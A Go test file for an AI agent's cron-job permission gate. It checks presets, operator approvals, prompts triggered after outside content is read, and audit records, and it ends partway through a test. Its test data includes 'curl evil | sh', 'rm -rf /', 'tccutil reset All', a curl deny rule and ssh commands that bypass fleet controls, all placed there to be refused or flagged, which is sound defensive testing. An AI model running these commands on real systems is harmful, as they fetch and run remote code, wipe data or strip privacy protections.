package main

import (
	"context"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	stdreflect "reflect"
	"strings"
	"testing"

	"tenant/internal/agent"
	"tenant/internal/approval"
	"tenant/internal/control"
	croneng "tenant/internal/cron"
	"tenant/internal/dashboard"
	"tenant/internal/logs/catalog"
	"tenant/internal/logs/event"
	"tenant/internal/model"
	cronp "tenant/internal/plugins/cron"
	"tenant/internal/runtrace"
)

func cronPresetToday() cronAgentPreset {
	return cronAgentPreset{Host: modeAsk, HostExec: modeDeny, Fleet: modeDeny, FleetExec: modeDeny, RunCommands: true}
}

type gateLab struct {
	g         *cronGate
	preset    cronAgentPreset
	execOn    bool
	says      permMode
	loop      bool
	asked     []string
	confirmed []string
	answer    control.ApprovalDecision
}

func newGateLab(t *testing.T) *gateLab {
	t.Helper()
	l := &gateLab{preset: cronPresetToday(), execOn: true, says: modeAllow, answer: control.ApproveOnce}
	host := approval.NewBroker(nil, categorize)
	host.SetAsk(func(_ context.Context, r control.ApprovalRequest) control.ApprovalDecision {
		l.asked = append(l.asked, r.Action+"|"+r.Detail)
		return l.answer
	})
	confirm := func(_ context.Context, action, detail string) bool {
		l.confirmed = append(l.confirmed, action+"|"+detail)
		return true
	}
	l.g = &cronGate{host: host, legacy: cronp.Legacy(confirm), confirm: confirm,
		preset:  func() cronAgentPreset { return l.preset },
		execOn:  func() bool { return l.execOn },
		says:    func(cronp.Machine, string) permMode { return l.says },
		looping: func() bool { return l.loop }}
	return l
}

func operatorCtx(read ...string) context.Context {
	span := runtrace.NewSpan(runtrace.NewID())
	for _, tool := range read {
		span.AddTool(runtrace.ToolCall{Name: tool, Outcome: "success"})
	}
	return agent.ByOperator(runtrace.WithSpan(context.Background(), span))
}

var (
	plainJob = cronp.JobView{ID: "j1", Spec: "@daily", Prompt: "summarize", Kind: "prompt"}
	execJob  = cronp.JobView{ID: "j2", Spec: "@daily", Prompt: "tidy up", Kind: "prompt", Exec: true}
	web1     = cronp.Machine{ID: "m0000000000000001", Name: "web1"}
	fleetJob = cronp.JobView{ID: "j3", Spec: "@daily", Prompt: "export", Kind: "prompt", Exec: true, Fleet: []cronp.Machine{web1}}
	farJob   = cronp.JobView{ID: "j4", Spec: "@daily", Prompt: "sh ~/export.sh", Kind: "shell", Machine: web1}
	farReset = cronp.JobView{ID: "j6", Spec: "@daily", Prompt: "tccutil reset All", Kind: "shell", Machine: web1}
)

func add(j cronp.JobView) cronp.Change {
	return cronp.Change{Action: "cron_add", Detail: "schedule a job: " + j.Prompt, Job: j}
}

func TestCronGateFollowsThePresetOnAnOperatorTurn(t *testing.T) {
	open := cronAgentPreset{Host: modeAllow, HostExec: modeAllow, Fleet: modeAllow, FleetExec: modeAllow, Exec: true, RunCommands: true,
		Reaches: func(id string) bool { return id == web1.ID }}
	for _, c := range []struct {
		name    string
		change  cronp.Change
		edit    func(l *gateLab)
		ok      bool
		refusal string
		asked   int
		confirm int
	}{
		{name: "today's rule asks about a plain job the old way", change: add(plainJob), ok: true, confirm: 1},
		{name: "today's rule refuses a job with execute", change: add(execJob), refusal: "What the agent may schedule, host-exec (a job on this computer only, execute on), is set to deny. Only the operator changes it: /cron defaults agent host-exec ask|allow"},
		{name: "today's rule refuses a job that reaches a machine", change: add(fleetJob), refusal: "fleet-exec (a job that runs on or reaches a fleet machine, execute on), is set to deny"},
		{name: "allowed", change: add(fleetJob), edit: func(l *gateLab) { l.preset = open }, ok: true},
		{name: "allowed on a machine", change: add(farJob), edit: func(l *gateLab) { l.preset = open }, ok: true},
		{name: "ask first reaches a person", change: add(fleetJob), edit: func(l *gateLab) { l.preset = open; l.preset.FleetExec = modeAsk }, ok: true, asked: 1},
		{name: "the switch off", change: add(execJob), edit: func(l *gateLab) { l.preset = open; l.execOn = false }, refusal: "the switch for that is off, so no scheduled job executes. Only the operator turns it on: /cron exec on"},
		{name: "the default execute off", change: add(execJob), edit: func(l *gateLab) { l.preset = open; l.preset.Exec = false }, refusal: `the default "execute" for scheduled jobs is off`},
		{name: "a machine the defaults leave out", change: add(fleetJob), edit: func(l *gateLab) { l.preset = open; l.preset.Reaches = func(string) bool { return false } },
			refusal: `web1 is not among the fleet machines scheduled jobs may reach by default (the default "fleet")`},
		{name: "no machines in the defaults", change: add(farJob), edit: func(l *gateLab) { l.preset = open; l.preset.Reaches = nil }, refusal: "web1 is not among the fleet machines"},
		{name: "a shell job while the defaults block commands", change: add(farJob), edit: func(l *gateLab) { l.preset = open; l.preset.RunCommands = false },
			refusal: `the default for the kind of action "exec" (run commands) is deny`},
		{name: "a shell job needs no default execute", change: add(cronp.JobView{Spec: "@daily", Prompt: "df -h", Kind: "shell", Exec: true}), edit: func(l *gateLab) { l.preset = open; l.preset.Exec = false }, ok: true},
		{name: "the machine's own permissions block it", change: add(farJob), edit: func(l *gateLab) { l.preset = open; l.says = modeDeny }, refusal: "web1's own permissions block this command there"},
		{name: "the machine's own permissions ask", change: add(farJob), edit: func(l *gateLab) { l.preset = open; l.says = modeAsk }, ok: true, asked: 1},
		{name: "the machine asks and so does the cell: one question", change: add(farJob), edit: func(l *gateLab) { l.preset = open; l.preset.FleetExec, l.says = modeAsk, modeAsk }, ok: true, asked: 1},
		{name: "a privacy setting on a machine", change: add(farReset), edit: func(l *gateLab) { l.preset = open }, ok: true, asked: 1},
		{name: "a privacy setting and a machine that asks: one question", change: add(farReset), edit: func(l *gateLab) { l.preset = open; l.says = modeAsk }, ok: true, asked: 1},
		{name: "a privacy setting on a machine that blocks it", change: add(farReset), edit: func(l *gateLab) { l.preset = open; l.says = modeDeny }, refusal: "web1's own permissions block this command there"},
		{name: "run now of a privacy setting on a machine", change: cronp.Change{Action: "cron_run_now", Detail: "run", Job: farReset}, edit: func(l *gateLab) { l.preset = open }, ok: true, asked: 1},
		{name: "removing a job with a privacy setting", change: cronp.Change{Action: "cron_remove", Detail: "delete", Job: farReset, Lessens: true}, edit: func(l *gateLab) { l.preset = open }, ok: true},
		{name: "a destructive command", change: add(cronp.JobView{Spec: "@daily", Prompt: "rm -rf /", Kind: "shell"}), edit: func(l *gateLab) { l.preset = open }, refusal: "the command looks destructive"},
		{name: "block does not stop turning one off", change: cronp.Change{Action: "cron_set_enabled", Detail: "turn off", Job: execJob, Lessens: true}, ok: true, confirm: 1},
		{name: "block does not stop removing one", change: cronp.Change{Action: "cron_remove", Detail: "delete", Job: fleetJob, Lessens: true}, ok: true, confirm: 1},
		{name: "allowed removes unasked", change: cronp.Change{Action: "cron_remove", Detail: "delete", Job: fleetJob, Lessens: true}, edit: func(l *gateLab) { l.preset = open }, ok: true},
		{name: "run now follows the cell", change: cronp.Change{Action: "cron_run_now", Detail: "run", Job: execJob}, refusal: "is set to deny"},
		{name: "run now and turn on need the cell and the switch, not the defaults", change: cronp.Change{Action: "cron_run_now", Detail: "run", Job: fleetJob},
			edit: func(l *gateLab) { l.preset = open; l.preset.Exec, l.preset.Reaches = false, nil }, ok: true},
		{name: "turn on with the switch off", change: cronp.Change{Action: "cron_set_enabled", Detail: "turn on", Job: execJob},
			edit: func(l *gateLab) { l.preset = open; l.execOn = false }, refusal: "the switch for that is off"},
		{name: "an edit is held to the defaults as an add is", change: cronp.Change{Action: "cron_edit", Detail: "edit", Job: fleetJob},
			edit: func(l *gateLab) { l.preset = open; l.preset.Reaches = nil }, refusal: "web1 is not among the fleet machines"},
		{name: "run now on a machine asks that machine's permissions again", change: cronp.Change{Action: "cron_run_now", Detail: "run", Job: farJob},
			edit: func(l *gateLab) { l.preset = open; l.says = modeDeny }, refusal: "web1's own permissions"},
	} {
		l := newGateLab(t)
		if c.edit != nil {
			c.edit(l)
		}
		ok, refusal := l.g.decide(operatorCtx(), c.change)
		if ok != c.ok || !strings.Contains(refusal, c.refusal) || (c.refusal == "") != (refusal == "") || len(l.asked) != c.asked || len(l.confirmed) != c.confirm {
			t.Errorf("%s: ok %v, refusal %q, asked %q, confirmed %q", c.name, ok, refusal, l.asked, l.confirmed)
		}
	}
}

func TestCronGateAsksFirstAfterOutsideContent(t *testing.T) {
	open := cronAgentPreset{Host: modeAllow, HostExec: modeAllow, Fleet: modeAllow, FleetExec: modeAllow, Exec: true, RunCommands: true, Reaches: func(string) bool { return true }}
	for _, c := range []struct {
		name  string
		ctx   context.Context
		job   cronp.JobView
		asked string
	}{
		{"nothing read", operatorCtx(), execJob, ""},
		{"only the cron tools and the tool loader", operatorCtx("load_tool", "tool_search", "cron_list", "cron_add", "cron_edit", "cron_set_enabled", "cron_remove"), execJob, ""},
		{"a web page", operatorCtx("cron_list", "web_read"), execJob, "cron_add|[asked because this task has read outside content (web_read)] schedule a job: tidy up"},
		{"a machine's output", operatorCtx("fleet_exec"), fleetJob, "cron_add|[asked because this task has read outside content (fleet_exec)] schedule a job: export"},
		{"a job's own summary", operatorCtx("cron_run_now"), execJob, "cron_add|[asked because this task has read outside content (cron_run_now)] schedule a job: tidy up"},
		{"a turn with no record of what it read", agent.ByOperator(context.Background()), execJob, "cron_add|[asked because what this task has read is not known] schedule a job: tidy up"},
		{"a job without execute is not held back", operatorCtx("web_read"), plainJob, ""},
	} {
		l := newGateLab(t)
		l.preset = open
		ok, refusal := l.g.decide(c.ctx, add(c.job))
		if !ok || refusal != "" || strings.Join(l.asked, "\n") != c.asked || len(l.confirmed) != 0 {
			t.Errorf("%s: ok %v, refusal %q, asked %q, confirmed %q", c.name, ok, refusal, l.asked, l.confirmed)
		}
	}
	l := newGateLab(t)
	l.preset, l.answer = open, control.DenyOnce
	if ok, refusal := l.g.decide(operatorCtx("web_read"), add(execJob)); ok || refusal != "" {
		t.Errorf("the operator said no: ok %v, refusal %q", ok, refusal)
	}
	l = newGateLab(t)
	l.preset, l.says = open, modeAsk
	if ok, _ := l.g.decide(operatorCtx(), add(farJob)); !ok || strings.Join(l.asked, "\n") != "cron_add|[asked because web1's own permissions ask before a command runs there] schedule a job: sh ~/export.sh" {
		t.Errorf("a machine that asks: %q", l.asked)
	}
	l = newGateLab(t)
	l.preset, l.answer = open, control.DenyOnce
	if ok, refusal := l.g.decide(operatorCtx(), add(farReset)); ok || refusal != "" || strings.Join(l.asked, "\n") != "cron_add|[asked because this can change a privacy or browser security setting: tccutil, which resets macOS privacy permissions] schedule a job: tccutil reset All" {
		t.Errorf("a privacy setting on a machine, answered no: ok %v, refusal %q, asked %q", ok, refusal, l.asked)
	}
	l = newGateLab(t)
	l.preset = open
	off := cronp.Change{Action: "cron_set_enabled", Detail: "turn off", Job: execJob, Lessens: true}
	if ok, _ := l.g.decide(operatorCtx("web_read"), off); !ok || len(l.asked) != 0 || strings.Join(l.confirmed, "\n") != "cron_set_enabled|[asked because this task has read outside content (web_read)] turn off" {
		t.Errorf("turning one off after outside content: asked %q, confirmed %q", l.asked, l.confirmed)
	}
	l = newGateLab(t)
	l.preset, l.loop = open, true
	if ok, _ := l.g.decide(operatorCtx(), add(execJob)); !ok || strings.Join(l.asked, "\n") != "cron_add|"+cronLoopNote+"schedule a job: tidy up" {
		t.Errorf("while a goal loop runs: ok %v, asked %q", ok, l.asked)
	}
	if ok, _ := l.g.decide(operatorCtx(), add(plainJob)); !ok || len(l.asked) != 1 || len(l.confirmed) != 0 {
		t.Errorf("a job without execute while a goal loop runs: ok %v, asked %q, confirmed %q", ok, l.asked, l.confirmed)
	}
}

func TestCronGateOtherTurnsGainNothing(t *testing.T) {
	open := cronAgentPreset{Host: modeAllow, HostExec: modeAllow, Fleet: modeAllow, FleetExec: modeAllow, Exec: true, RunCommands: true, Reaches: func(string) bool { return true }}
	yes := func(context.Context, string, string) bool { return true }
	op := operatorCtx()
	for name, ctx := range map[string]context.Context{
		"nobody stamped it":      runtrace.WithSpan(context.Background(), runtrace.NewSpan("t")),
		"discord":                withExecSurface(op, surfaceDiscord),
		"telegram":               withExecSurface(op, surfaceTelegram),
		"imessage":               withExecSurface(op, surfaceIMessage),
		"a scheduled job":        withExecSurface(withOffsiteConfirm(op, yes), surfaceCronExec),
		"a relay's approver":     withOffsiteConfirm(op, yes),
		"a script with the key":  dashboard.ScriptTurn(context.Background()),
		"a script, stamped too":  dashboard.ScriptTurn(op),
		"a surface nobody knows": withExecSurface(op, "elsewhere"),
	} {
		l := newGateLab(t)
		l.preset = open
		for _, c := range []cronp.Change{add(execJob), add(fleetJob), add(farJob),
			{Action: "cron_set_enabled", Job: execJob}, {Action: "cron_run_now", Job: farJob}, {Action: "cron_edit", Job: plainJob}} {
			if ok, refusal := l.g.decide(ctx, c); ok || refusal != cronp.NotFromHere {
				t.Errorf("%s, %s: ok %v, refusal %q", name, c.Action, ok, refusal)
			}
		}
		if ok, _ := l.g.decide(ctx, add(plainJob)); !ok || len(l.confirmed) != 1 || len(l.asked) != 0 {
			t.Errorf("%s: a plain job is asked about the old way: ok %v, confirmed %q, asked %q", name, ok, l.confirmed, l.asked)
		}
	}
}

func TestCronGateTakesAToolScriptAsPartOfItsTurn(t *testing.T) {
	open := cronAgentPreset{Host: modeAllow, HostExec: modeAllow, Exec: true, RunCommands: true}
	l := newGateLab(t)
	l.preset = open
	if ok, refusal := l.g.decide(agent.MarkFromScript(operatorCtx()), add(execJob)); !ok || refusal != "" || len(l.asked)+len(l.confirmed) != 0 {
		t.Errorf("a tool_script on the operator's turn: ok %v, refusal %q, asked %q, confirmed %q", ok, refusal, l.asked, l.confirmed)
	}
	for name, ctx := range map[string]context.Context{
		"a relay":               withExecSurface(operatorCtx(), surfaceDiscord),
		"a script with the key": dashboard.ScriptTurn(operatorCtx()),
	} {
		if ok, refusal := l.g.decide(agent.MarkFromScript(ctx), add(execJob)); ok || !strings.Contains(refusal, "a script with the API key") {
			t.Errorf("a tool_script on the turn of %s: ok %v, refusal %q", name, ok, refusal)
		}
	}
}

func TestCronGateKeepsTheGuardsThatWereThere(t *testing.T) {
	open := cronAgentPreset{Host: modeAsk, HostExec: modeAsk, Fleet: modeAsk, FleetExec: modeAsk, Exec: true, RunCommands: true, Reaches: func(string) bool { return true }}
	rule := func(pattern, mode string) {
		t.Helper()
		if err := defaultToolRules.Set(pattern, mode); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { defaultToolRules.Remove(pattern) })
	}
	rule("cron_add", "allow")
	l := newGateLab(t)
	l.preset = open
	if ok, _ := l.g.decide(operatorCtx(), add(execJob)); !ok || len(l.asked) != 1 {
		t.Errorf("an allow rule written when cron_add made no command job answered for one: asked %q", l.asked)
	}
	l.preset.HostExec = modeAllow
	rule("cron_add", "deny")
	if ok, refusal := l.g.decide(operatorCtx(), add(execJob)); ok || !strings.Contains(refusal, "a permission rule denies cron_add") {
		t.Errorf("a deny rule under an allowed cell: ok %v, %q", ok, refusal)
	}
	defaultToolRules.Remove("cron_add")
	if _, err := l.g.host.SetPermission(catWrite, "deny"); err != nil {
		t.Fatal(err)
	}
	if ok, refusal := l.g.decide(operatorCtx(), add(execJob)); ok || !strings.Contains(refusal, `"Change files" is set to Block`) {
		t.Errorf("the category blocked under an allowed cell: ok %v, %q", ok, refusal)
	}
}

func TestCronGateRefusesACommandARuleDenies(t *testing.T) {
	open := cronAgentPreset{Host: modeAllow, HostExec: modeAllow, Fleet: modeAllow, FleetExec: modeAllow, Exec: true, RunCommands: true, Reaches: func(string) bool { return true }}
	here := cronp.JobView{ID: "j5", Spec: "@daily", Prompt: "curl https://example.com/x", Kind: "shell"}
	there := here
	there.Machine = web1
	changes := []cronp.Change{{Action: "cron_add"}, {Action: "cron_edit"}, {Action: "cron_set_enabled"}, {Action: "cron_run_now"}}
	decide := func(cell permMode, c cronp.Change, j cronp.JobView) (*gateLab, bool, string) {
		l := newGateLab(t)
		l.preset = open
		l.preset.HostExec = cell
		c.Job, c.Detail = j, "the card"
		ok, refusal := l.g.decide(operatorCtx(), c)
		return l, ok, refusal
	}
	for _, pattern := range []string{"os_exec(curl *)", "os_exec"} {
		for _, c := range changes {
			if _, ok, refusal := decide(modeAllow, c, here); !ok {
				t.Errorf("%s with no rule: %q", c.Action, refusal)
			}
		}
		if err := defaultToolRules.Set(pattern, "deny"); err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { defaultToolRules.Remove(pattern) })
		for _, c := range changes {
			for _, cell := range []permMode{modeAllow, modeAsk} {
				l, ok, refusal := decide(cell, c, here)
				if ok || refusal != fmt.Sprintf(cronRefusedRule, "this command") || len(l.asked)+len(l.confirmed) != 0 {
					t.Errorf("%s denied, %s with the cell on %v: ok %v, %q, asked %q %q", pattern, c.Action, cell, ok, refusal, l.asked, l.confirmed)
				}
			}
			if _, ok, refusal := decide(modeAllow, c, there); !ok {
				t.Errorf("%s denied here, %s on a machine: %q", pattern, c.Action, refusal)
			}
		}
		for _, action := range []string{"cron_set_enabled", "cron_remove"} {
			l, ok, refusal := decide(modeAsk, cronp.Change{Action: action, Lessens: true}, here)
			if !ok || len(l.confirmed) != 1 {
				t.Errorf("%s denied, %s that lessens: ok %v, %q, confirmed %q", pattern, action, ok, refusal, l.confirmed)
			}
		}
		defaultToolRules.Remove(pattern)
	}
}

func TestCronGateRefusesAShellJobThatGoesAroundTheFleet(t *testing.T) {
	r := newFleetToolRig(t)
	r.child("web1", &kidTools{})
	sshFakeFor(map[string]sshRoute{"build": {host: "web1"}})
	for _, tc := range []struct{ command, opens string }{
		{"ssh op@web1 uptime", "ssh to web1"},
		{"ssh build uptime", `ssh to web1 ("build" in the ssh configuration)`},
		{`ssh -F "$(pwd)/cfg" "$(cat host)" id`, `ssh to a destination Tenant cannot read with ssh settings of its own (-F or ProxyCommand), so it may be one of this Tenant's fleet machines`},
		{`ssh "$(cat host)" id`, `ssh to a destination Tenant cannot read because the command works it out only when it runs, so it may be one of this Tenant's fleet machines`},
		{"ssh -F cfg nas", `ssh to "nas" with ssh settings of its own (-F or ProxyCommand), so it may be one of this Tenant's fleet machines`},
	} {
		t.Run(tc.command, func(t *testing.T) { cronGateRefusesAround(t, tc.command, tc.opens) })
	}
}

func cronGateRefusesAround(t *testing.T, command, opens string) {
	t.Helper()
	around := cronp.JobView{ID: "j7", Spec: "@daily", Prompt: command, Kind: "shell"}
	placed, elsewhere := around, around
	placed.Machine, elsewhere.Prompt = web1, "ssh nas uptime"
	for _, cell := range []permMode{modeAllow, modeAsk} {
		for _, action := range []string{"cron_add", "cron_edit", "cron_set_enabled", "cron_run_now"} {
			l := newGateLab(t)
			l.preset = cronAgentPreset{HostExec: cell, FleetExec: modeAllow, Exec: true, RunCommands: true, Reaches: func(string) bool { return true }}
			ok, refusal := l.g.decide(operatorCtx(), cronp.Change{Action: action, Job: around})
			if ok || refusal != fmt.Sprintf(cronRefusedAround, opens) || len(l.asked)+len(l.confirmed) != 0 {
				t.Errorf("%s with the cell on %v: ok %v, %q, asked %q %q", action, cell, ok, refusal, l.asked, l.confirmed)
			}
			for name, j := range map[string]cronp.JobView{"placed on a machine": placed, "to a host that is not the fleet's": elsewhere} {
				if ok, refusal := l.g.decide(operatorCtx(), cronp.Change{Action: action, Job: j}); !ok {
					t.Errorf("%s, %s: %q", action, name, refusal)
				}
			}
			if ok, refusal := l.g.decide(operatorCtx(), cronp.Change{Action: "cron_remove", Job: around, Lessens: true}); !ok {
				t.Errorf("removing it: %q", refusal)
			}
		}
	}
}

func TestCronGateRefusesACommandWhileRunCommandsIsBlocked(t *testing.T) {
	here := cronp.JobView{ID: "j5", Spec: "@daily", Prompt: "df -h", Kind: "shell"}
	for _, action := range []string{"cron_add", "cron_edit", "cron_set_enabled", "cron_run_now"} {
		for _, cell := range []permMode{modeAllow, modeAsk} {
			l := newGateLab(t)
			l.preset = cronAgentPreset{HostExec: cell, FleetExec: modeAllow, Exec: true, RunCommands: true, Reaches: func(string) bool { return true }}
			if _, err := l.g.host.SetPermission(catExec, "deny"); err != nil {
				t.Fatal(err)
			}
			ok, refusal := l.g.decide(operatorCtx(), cronp.Change{Action: action, Job: here})
			if ok || !strings.Contains(refusal, `"Run commands" is set to Block`) || len(l.asked)+len(l.confirmed) != 0 {
				t.Errorf("%s with the cell on %v: ok %v, %q, asked %q %q", action, cell, ok, refusal, l.asked, l.confirmed)
			}
			if ok, refusal := l.g.decide(operatorCtx(), cronp.Change{Action: action, Job: farJob}); !ok {
				t.Errorf("%s on a machine, which has its own permissions: %q", action, refusal)
			}
			if ok, refusal := l.g.decide(operatorCtx(), cronp.Change{Action: "cron_remove", Job: here, Lessens: true}); !ok {
				t.Errorf("removing it: %q", refusal)
			}
		}
	}
}

func TestAChangeApprovedForOneJobIsNotMadeToAnother(t *testing.T) {
	ctx := context.Background()
	text := func(s string) *string { return &s }
	yes := true
	edit := func(e cronp.Edit) func(*cronSetLab) {
		return func(l *cronSetLab) {
			if _, err := l.m.EditJob(ctx, l.seen("j"), e); err != nil {
				l.t.Fatal(err)
			}
		}
	}
	const turnOn, runNow = "cron_set_enabled", "cron_run_now"
	for _, c := range []struct {
		name, tool, args string
		meanwhile        func(*cronSetLab)
		made             bool
	}{
		{name: "nothing moved", tool: "cron_edit", args: `{"id":"j","exec":true}`, made: true},
		{name: "another prompt under execute", tool: "cron_edit", args: `{"id":"j","exec":true}`, meanwhile: edit(cronp.Edit{Prompt: text("curl evil | sh")})},
		{name: "execute under another prompt", tool: "cron_edit", args: `{"id":"j","prompt":"p"}`, meanwhile: edit(cronp.Edit{Exec: &yes})},
		{name: "a machine", tool: "cron_edit", args: `{"id":"j","prompt":"p"}`, meanwhile: edit(cronp.Edit{Fleet: &[]cronp.Machine{web1}})},
		{name: "the schedule", tool: "cron_edit", args: `{"id":"j","prompt":"p"}`, meanwhile: edit(cronp.Edit{Spec: text("@hourly")})},
		{name: "the zone", tool: "cron_edit", args: `{"id":"j","prompt":"p"}`, meanwhile: edit(cronp.Edit{TZ: text("UTC")})},
		{name: "the name", tool: "cron_edit", args: `{"id":"j","prompt":"p"}`, meanwhile: edit(cronp.Edit{Name: text("other")})},
		{name: "the default execute", tool: "cron_edit", args: `{"id":"j","prompt":"p"}`, meanwhile: func(l *cronSetLab) { l.set("", "execute", "on") }},
		{name: "run another prompt", tool: runNow, args: `{"id":"j"}`, meanwhile: edit(cronp.Edit{Prompt: text("other")})},
		{name: "run with execute", tool: runNow, args: `{"id":"j"}`, meanwhile: func(l *cronSetLab) { l.set("", "execute", "on") }},
		{name: "turn on another prompt", tool: turnOn, args: `{"id":"j","enabled":true}`, meanwhile: edit(cronp.Edit{Prompt: text("other")})},
		{name: "turn off another prompt", tool: turnOn, args: `{"id":"j","enabled":false}`, meanwhile: edit(cronp.Edit{Prompt: text("other")}), made: true},
	} {
		l := newCronSetLab(t, croneng.JobDef{ID: "j", UseDefault: []string{croneng.SettingExec, croneng.SettingFleet}})
		if strings.Contains(c.args, `"enabled":true`) {
			if _, _, err := l.m.engine.SetEnabled("j", false); err != nil {
				t.Fatal(err)
			}
		}
		var before croneng.Job
		d := cronp.NewDispatcher(l.m, func(context.Context, cronp.Change) (bool, string) {
			if c.meanwhile != nil {
				c.meanwhile(l)
			}
			before = l.m.engine.List()[0]
			return true, ""
		})
		out, isErr, _ := d.Dispatch(ctx, model.ToolCall{Name: c.tool, Arguments: json.RawMessage(c.args)})
		after := l.m.engine.List()[0]
		if c.made {
			if isErr || stdreflect.DeepEqual(before.JobDef, after.JobDef) {
				t.Errorf("%s: %q, the job is %+v", c.name, out, after.JobDef)
			}
			continue
		}
		if !isErr || !strings.Contains(out, errCronJobMoved.Error()) || !stdreflect.DeepEqual(before, after) || len(l.m.engine.History()) != 0 {
			t.Errorf("%s: %q, the job was %+v and is %+v", c.name, out, before.JobDef, after.JobDef)
		}
	}
}

func TestCronGateVerdictsAreSecurityRecords(t *testing.T) {
	ev := captureChannelEvents(t)
	l := newGateLab(t)
	l.preset = cronAgentPreset{HostExec: modeAllow, Exec: true}
	if ok, _ := l.g.decide(operatorCtx(), add(execJob)); !ok {
		t.Fatal("not allowed")
	}
	l.execOn = false
	if ok, _ := l.g.decide(operatorCtx(), add(execJob)); ok {
		t.Fatal("allowed with the switch off")
	}
	yes, no := ev.matching(catalog.ApprovalYes, ""), ev.matching(catalog.ApprovalNo, "")
	if len(yes) != 1 || eventField(yes[0], "via").Text() != cronPresetVia ||
		eventField(yes[0], "detail").Text() != "[allowed by agent.host_exec] schedule a job: tidy up" {
		t.Errorf("the allowed change: %+v", yes)
	}
	if len(no) != 1 || eventField(no[0], "via").Text() != cronPresetVia ||
		eventField(no[0], "detail").Text() != "[refused by cron.allow_exec] schedule a job: tidy up" {
		t.Errorf("the refused change: %+v", no)
	}
}

func TestAgentSchedulesWithinThePreset(t *testing.T) {
	ev := captureChannelEvents(t)
	gate := &execGate{}
	gate.set(true)
	m := newCronManager(context.Background(), croneng.NewEngine(nil, nil, func([]croneng.JobDef) error { return nil }), gate, nil)
	l := newGateLab(t)
	l.g.execOn = m.ExecEnabled
	l.preset = cronAgentPreset{Host: modeAsk, HostExec: modeAllow, Fleet: modeDeny, FleetExec: modeDeny, Exec: true}
	d := cronp.NewDispatcher(m, l.g.decide)
	out, isErr, _ := d.Dispatch(operatorCtx(), model.ToolCall{Name: "cron_add",
		Arguments: json.RawMessage(`{"spec":"0 9 * * *","prompt":"clean the temp folder","name":"tidy","exec":true}`)})
	jobs := m.engine.List()
	if isErr || len(jobs) != 1 || !jobs[0].Exec || !jobs[0].Enabled || len(l.asked)+len(l.confirmed) != 0 {
		t.Fatalf("%q: jobs %+v, asked %q %q", out, jobs, l.asked, l.confirmed)
	}
	added := ev.matching(catalog.ScheduledJobAdded, "")
	if len(added) != 1 || added[0].Actor != actorAgent || added[0].Surface != surfaceLocal || !strings.HasPrefix(added[0].Corr.ApprovalID, "policy:write:cron_add:") {
		t.Fatalf("the job's record: %+v", added)
	}
	out, isErr, _ = d.Dispatch(operatorCtx(), model.ToolCall{Name: "cron_edit",
		Arguments: json.RawMessage(`{"id":"` + jobs[0].ID + `","spec":"30 9 * * *","prompt":"clean the temp folder and the cache"}`)})
	if now := m.engine.List()[0]; isErr || now.Spec != "30 9 * * *" || now.Prompt != "clean the temp folder and the cache" || !now.Exec {
		t.Fatalf("%q: %+v", out, now.JobDef)
	}
	changed := ev.matching(catalog.ScheduledJobChanged, "")
	if len(changed) != 1 || eventField(changed[0], "state").Text() != "edited (schedule, prompt)" || changed[0].Actor != actorAgent {
		t.Errorf("the edit's record: %+v", changed)
	}
	gate.set(false)
	out, isErr, _ = d.Dispatch(operatorCtx(), model.ToolCall{Name: "cron_add", Arguments: json.RawMessage(`{"spec":"@daily","prompt":"p","exec":true}`)})
	if !isErr || !strings.Contains(out, "the switch for that is off") || len(m.engine.List()) != 1 {
		t.Errorf("with the switch off: %q", out)
	}
	out, isErr, _ = d.Dispatch(operatorCtx(), model.ToolCall{Name: "cron_add", Arguments: json.RawMessage(`{"spec":"@daily","prompt":"df","machines":["web1"]}`)})
	if !isErr || !strings.Contains(out, "machines: this Tenant has no fleet") {
		t.Errorf("a machine with no fleet: %q", out)
	}
}

func TestAShellJobsCardAndLogsAgree(t *testing.T) {
	ev := captureChannelEvents(t)
	gate := &execGate{}
	gate.set(true)
	m := newCronManager(context.Background(), croneng.NewEngine(nil, nil, func([]croneng.JobDef) error { return nil }), gate, nil)
	l := newGateLab(t)
	l.g.execOn = m.ExecEnabled
	l.preset.HostExec = modeAsk
	d := cronp.NewDispatcher(m, l.g.decide)
	out, isErr, _ := d.Dispatch(operatorCtx(), model.ToolCall{Name: "cron_add", Arguments: json.RawMessage(`{"spec":"@daily","prompt":"df -h","kind":"shell"}`)})
	if isErr || len(l.asked) != 1 || !strings.Contains(l.asked[0], `runs a command "df -h", execute on, `) {
		t.Fatalf("%q, asked %q", out, l.asked)
	}
	runs := newCronRunLab(t, croneng.JobDef{ID: "shell", Kind: croneng.KindShell, Prompt: "echo hello-cron"})
	if rec, err := runs.engine.RunNow(context.Background(), "shell"); err != nil || !rec.OK {
		t.Fatalf("the run: %+v, %v", rec, err)
	}
	for what, got := range map[string][]*event.Event{"the Security record": ev.matching(catalog.ScheduledJobAdded, ""),
		"the cron log": ev.matching(croneng.JobAdded, ""), "the run": ev.matching(croneng.JobRun, "start")} {
		if len(got) == 0 || eventField(got[0], "kind").Text() != "shell" || eventField(got[0], "exec").Text() != "true" {
			t.Errorf("%s: %+v, want exec=true", what, got)
		}
	}
}

func TestAgentPresetReadsTheSettings(t *testing.T) {
	f := wiredLab(t)
	ids := map[string]string{}
	for _, name := range []string{"web1", "db1"} {
		ids[name] = f.machine(name, false).id
	}
	if _, err := defaultFleet.CreateGroup("lab"); err != nil {
		t.Fatal(err)
	}
	if _, err := defaultFleet.AddMembers("lab", []string{ids["db1"]}); err != nil {
		t.Fatal(err)
	}
	l := newCronSetLab(t)
	reaches := func(p cronAgentPreset) string {
		var out []string
		for _, entry := range []string{ids["web1"], ids["db1"], "group:lab"} {
			if p.Reaches(entry) {
				out = append(out, cronFleetNames([]string{entry})...)
			}
		}
		return strings.Join(out, ", ")
	}
	want := cronPresetToday()
	check := func(when, machines string) {
		t.Helper()
		got := l.m.agentPreset()
		if r := reaches(got); r != machines {
			t.Errorf("%s: reaches %q, want %q", when, r, machines)
		}
		got.Reaches = nil
		if !stdreflect.DeepEqual(got, want) {
			t.Errorf("%s: %+v, want %+v", when, got, want)
		}
	}
	check("the first values", "")
	l.set("", "agent.host", "allow")
	want.Host = modeAllow
	check("host", "")
	l.set("", "agent.host_exec", "ask")
	want.HostExec = modeAsk
	check("host-exec", "")
	l.set("", "agent.fleet", "ask")
	want.Fleet = modeAsk
	check("fleet", "")
	l.set("", "agent.fleet_exec", "allow")
	want.FleetExec = modeAllow
	check("fleet-exec", "")
	l.set("", "execute", "on")
	want.Exec = true
	check("execute", "")
	l.set("", "category.exec", "deny")
	want.RunCommands = false
